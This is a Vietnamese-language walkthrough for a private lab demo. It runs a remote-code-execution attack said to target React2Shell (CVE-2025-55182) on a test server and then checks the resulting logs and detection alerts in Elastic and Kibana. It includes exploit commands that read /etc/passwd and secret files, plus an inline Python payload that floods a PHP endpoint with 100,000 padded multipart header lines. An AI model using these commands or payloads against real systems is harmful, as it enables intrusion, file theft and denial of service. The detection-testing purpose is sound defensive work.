# Demo flow — chạy tấn công từ máy "attacker" → xem log trên Elastic

Toàn bộ demo chỉ dùng 3 file **chạy trên máy attacker** (laptop của bạn,
KHÔNG cần SSH, KHÔNG cần portal):
- **exploit-remote.py** — tool tấn công CLI (khuyến nghị)
- **attack.py** — bản đơn giản (nếu cần minh họa payload)
- **es-query.py** — verify log đã về Elastic sau khi attack

Target: `10.1.50.20:4001/action` — React2Shell (CVE-2025-55182).
Máy chạy Elastic: `10.1.10.10:5601` (Kibana).

---

## Bước 0 — Chuẩn bị

Server phải đang chạy bare-metal lab (đã setup):
```bash
ssh root@10.1.50.20 'systemctl is-active cve-rsc cve-portal apache2'
# expected: active active active
```

Nếu chưa: dùng `remote.py` để deploy lại:
```bash
TARGET=webserver python remote.py exec "bash /tmp/setup-host-lab.sh"
```

---

## Bước 1 — Recon (chỉ test xem có endpoint không)

```powershell
python exploit-remote.py --target http://10.1.50.20:4001/action --check
```

Output:
```text
[*] Checking target: http://10.1.50.20:4001/action
    status: 404                ← /action GET return 404 là đúng (chỉ POST mới work)
    content-type: ?
    X-Powered-By: n/a
    body size: 9 bytes
```
→ Confirm target tồn tại, chỉ POST mới xử lý.

---

## Bước 2 — Tấn công RCE với lệnh tùy chọn

```powershell
python exploit-remote.py --target http://10.1.50.20:4001/action `
    --cmd "cat /etc/passwd; ls /var/www/cvelab; hostname"
```

Output:
```text
[*] Checking target: ... (không chạy nếu không có --check flag)
[+] POST http://10.1.50.20:4001/action (payload 941 bytes)
[!] Request failed (expected — gadget chiếm thenable): timed out

[*] Verdict: payload delivered, HTTP None.
[*] Output lệnh KHÔNG trả về trực tiếp — gadget chiếm thenable,
    connection treo trước khi response. Output chỉ in ra console của node server.
[*] Xem log trên server:
    ssh root@10.1.50.20 'journalctl -f -u cve-rsc | grep -E "PWN|ATTACK"'
```

**→ Bằng chứng khai thác: output có trong journald server-side.**

**Chú ý:** connection treo là bình thường; gadget chiếm `thenable` nên
`decodeReply()` không bao giờ resolve → HTTP response không được trả về.

---

## Bước 3 — Verify trên Elastic (không cần SSH, không cần Kibana credential?)

```powershell
python es-query.py --kw "__PWN_BEGIN__" --since 15
python es-query.py --kw "__EXEC_CMD__" --since 15
python es-query.py --kw "cat /etc/passwd" --since 15
```

Output mẫu:
```text
[hits=1] kw='__PWN_BEGIN__' index='logs-*' field='message'
  ts=2026-12-04T19:47:00.419+07:00 | ds=system.syslog | host=G1-WebServer-01
    msg: __PWN_BEGIN__

[hits=1] kw='__EXEC_CMD__' ...
  ts=2026-12-04T19:47:00.401+07:00
    msg: __EXEC_CMD__: id; hostname; cat /var/www/cvelab/secret.txt
```

→ **Log đã về Elastic, có đầy đủ:**
- `__EXEC_CMD__` — input lệnh attacker cho phép search theo content
- `__PWN_BEGIN__` / `__PWN_END__` — block output
- `uid=33(www-data)` — chứng minh code chạy với user webserver

---

## Bước 4 — Verify trên Kibana (optional — nếu muốn GUI)

Kibana: `http://10.1.10.10:5601/app/discover` → data view `logs-*` → time `Last 7 days`:

```text
message: "__PWN_BEGIN__" or message: "__EXEC_CMD__"
```

Hoặc trong data stream cụ thể:
```text
data_stream.dataset: "system.syslog" and message: "__EXEC_CMD__"
```

---

## Bước 5 — Verify trên server (SSH)

```bash
ssh root@10.1.50.20 \
  "journalctl -u cve-rsc --since '5 min ago' --no-pager | grep -A5 PWN"
```

Output:
```text
Dec 04 19:47:00 G1-WebServer-01 node[262705]: __PWN_BEGIN__
Dec 04 19:47:00 G1-WebServer-01 node[262705]: uid=33(www-data) ...
Dec 04 19:47:00 G1-WebServer-01 node[262705]: G1-WebServer-01
Dec 04 19:47:00 G1-WebServer-01 node[262705]: __PWN_END__
```

---

## Bước 6 — Mở Alert trong Kibana (rule T4/T5/T7 tự chạy)

Mở `Security → Alerts`:
```text
  Rule name: T7 - [Lab] Suspicious file access via execve
  Severity:  high
  Message:   type=EXECVE msg=audit(...): argc=2 a0="cat" a1="secret.txt"
  Time:      2026-12-04 19:47 UTC
```

→ **Đây chính là Incident Alert.**

---

## Thêm các kịch bản demo khác (tuỳ ý)

### Demo PHP2Shell (pre-condition — không phải RCE)

```powershell
# Cách 1 — qua portal (nếu có)
Invoke-RestMethod -Method POST http://10.1.50.20:8080/api/labs/php2shell/fire

# Cách 2 — direct POST từ Python (trong folder)
python -c "
import http.client
parts = []
parts.append('--b\r\nContent-Disposition: form-data; name=\"h0\"\r\n')
for i in range(100000):
    parts.append('X-Pad-%d: %s\r\n' % (i, 'a' * 32))
parts.append('\r\nv\r\n--b--\r\n')
body = ''.join(parts).encode()
c = http.client.HTTPConnection('10.1.50.20', 8082, timeout=90)
c.request('POST', '/index.php', body=body,
          headers={'Content-Type': 'multipart/form-data; boundary=--b'})
r = c.getresponse()
print('HTTP', r.status)
"

# Sau đó:
python es-query.py --kw "503" --index logs-apache.access-default --since 15
python es-query.py --kw "Allowed memory size" --index logs-system.syslog-default --since 15
```

### Demo KQL trong Kibana

```text
# Timeline tấn công React2Shell
message: "__EXEC_CMD__" or message: "__PWN_BEGIN__"

# Cả 2 CVE cùng lúc
message: ("__EXEC_CMD__" or "__PWN_BEGIN__") or
  (http.response.status_code: 503 and http.request.method: "POST")
```

---

## Tóm tắt — demo attack chỉ cần 2 lệnh

```powershell
# 1. Attack từ máy attacker
python exploit-remote.py --target http://10.1.50.20:4001/action `
    --cmd "cat /etc/passwd; id"

# 2. Verify trong Elastic
python es-query.py --kw "__PWN_BEGIN__" --since 10
python es-query.py --kw "__EXEC_CMD__" --since 10
```

**Đây chính là "demo tấn công thật"** — không cần portal, không cần nút,
chỉ là HTTP POST payload trực tiếp từ máy attacker.
